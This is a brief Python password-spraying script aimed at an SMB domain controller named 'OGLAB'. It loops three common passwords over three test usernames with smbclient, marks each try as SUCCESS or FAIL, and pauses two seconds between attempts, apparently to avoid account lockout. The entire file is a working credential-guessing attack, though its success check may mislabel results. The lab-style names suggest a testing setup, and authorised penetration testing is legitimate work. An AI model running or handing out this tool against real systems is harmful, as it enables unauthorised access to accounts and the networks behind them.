import subprocess
import time

usernames = ["test.user1", "test.user2", "test.user3"]
passwords = ["Summer2025!", "Password123", "TempPass!2025"]

domain = "OGLAB"
dc_ip = "192.168.100.1"

for password in passwords:
    for user in usernames:
        cmd = [
            "smbclient", "-L", f"//{dc_ip}/",
            "-U", f"{domain}\\{user}%{password}"
        ]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
        status = "FAIL" if "NT_STATUS_LOGON_FAILURE" in result.stdout else "SUCCESS"
        print(f"[{status}] {user}:{password}")
        time.sleep(2)
